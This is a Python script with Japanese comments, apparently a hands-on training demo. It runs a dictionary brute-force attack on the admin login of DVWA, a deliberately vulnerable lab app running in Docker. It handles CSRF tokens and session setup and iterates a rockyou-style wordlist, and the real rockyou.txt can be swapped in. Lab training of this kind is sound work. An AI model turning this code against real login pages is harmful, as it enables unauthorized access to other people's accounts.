"""
DVWA Brute Force (Low) の総当たり攻撃デモ。

標準ライブラリのみで書かれているので、Dockerの公式pythonイメージで
そのまま実行できます(pip installなど追加のセットアップは不要)。

ワードリストには rockyou.txt (実際の漏洩パスワードから作られた、
ペネトレーションテストで世界的に使われる定番辞書)風のサンプルを使用します。
詳しくは wordlists/rockyou-sample.txt のコメントを参照してください。

デフォルトの wordlists/rockyou-sample.txt の代わりに、
本物のrockyou.txt(やその他の辞書ファイル)を使いたい場合は、
第1引数にファイルパスを渡してください:

    python brute_force.py /path/to/rockyou.txt

実行方法は handson/README.md を参照してください。
"""

import http.cookiejar
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

BASE_URL = "http://host.docker.internal:4280"
TARGET_USER = "admin"
DEFAULT_WORDLIST_PATH = Path(__file__).parent / "wordlists" / "rockyou-sample.txt"


def load_wordlist(path):
    lines = Path(path).read_text(encoding="utf-8", errors="ignore").splitlines()
    return [line for line in lines if line and not line.startswith("#")]

cookie_jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cookie_jar))

TOKEN_RE = re.compile(r"name='user_token' value='([0-9a-f]+)'")


def fetch_login_token():
    with opener.open(f"{BASE_URL}/login.php") as res:
        body = res.read().decode()
    match = TOKEN_RE.search(body)
    if not match:
        raise RuntimeError("CSRFトークンが取得できませんでした。DVWAが起動しているか確認してください。")
    return match.group(1)


def login(username, password):
    token = fetch_login_token()
    data = urllib.parse.urlencode(
        {
            "username": username,
            "password": password,
            "Login": "Login",
            "user_token": token,
        }
    ).encode()
    opener.open(f"{BASE_URL}/login.php", data=data)


def set_security_level_low():
    # このスクリプト用のセッションは、ブラウザで設定したSecurity Levelとは別物なので、
    # ここでも明示的に Low に設定する(未設定だとデフォルトの Impossible のまま)。
    with opener.open(f"{BASE_URL}/security.php") as res:
        body = res.read().decode()
    token = TOKEN_RE.search(body).group(1)
    data = urllib.parse.urlencode(
        {"security": "low", "seclev_submit": "Submit", "user_token": token}
    ).encode()
    opener.open(f"{BASE_URL}/security.php", data=data)


def try_password(username, password):
    query = urllib.parse.urlencode(
        {"username": username, "password": password, "Login": "Login"}
    )
    with opener.open(f"{BASE_URL}/vulnerabilities/brute/index.php?{query}") as res:
        body = res.read().decode()
    return "incorrect" not in body


def main():
    wordlist_path = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_WORDLIST_PATH
    wordlist = load_wordlist(wordlist_path)
    print(f"[*] ワードリスト: {wordlist_path} ({len(wordlist)}件)")

    print("[*] admin/password でログインし、セッションを確立します...")
    login("admin", "password")

    print("[*] このスクリプトのセッションを Security Level: Low に設定します...")
    set_security_level_low()

    print(f"[*] ユーザー '{TARGET_USER}' のパスワードを総当たりで探索します...")
    start = time.monotonic()
    for i, candidate in enumerate(wordlist, start=1):
        print(f"    [{i}/{len(wordlist)}] 試行中: {candidate}")
        if try_password(TARGET_USER, candidate):
            elapsed = time.monotonic() - start
            print(f"[+] 発見: {candidate} ({i}回の試行, {elapsed:.1f}秒)")
            break
    else:
        elapsed = time.monotonic() - start
        print(f"[-] ワードリスト内には見つかりませんでした。({len(wordlist)}回の試行, {elapsed:.1f}秒)")


if __name__ == "__main__":
    try:
        main()
    except urllib.error.URLError as exc:
        print(f"[!] DVWAに接続できませんでした: {exc}")
        print("    'docker compose up -d' でDVWAが起動しているか確認してください。")
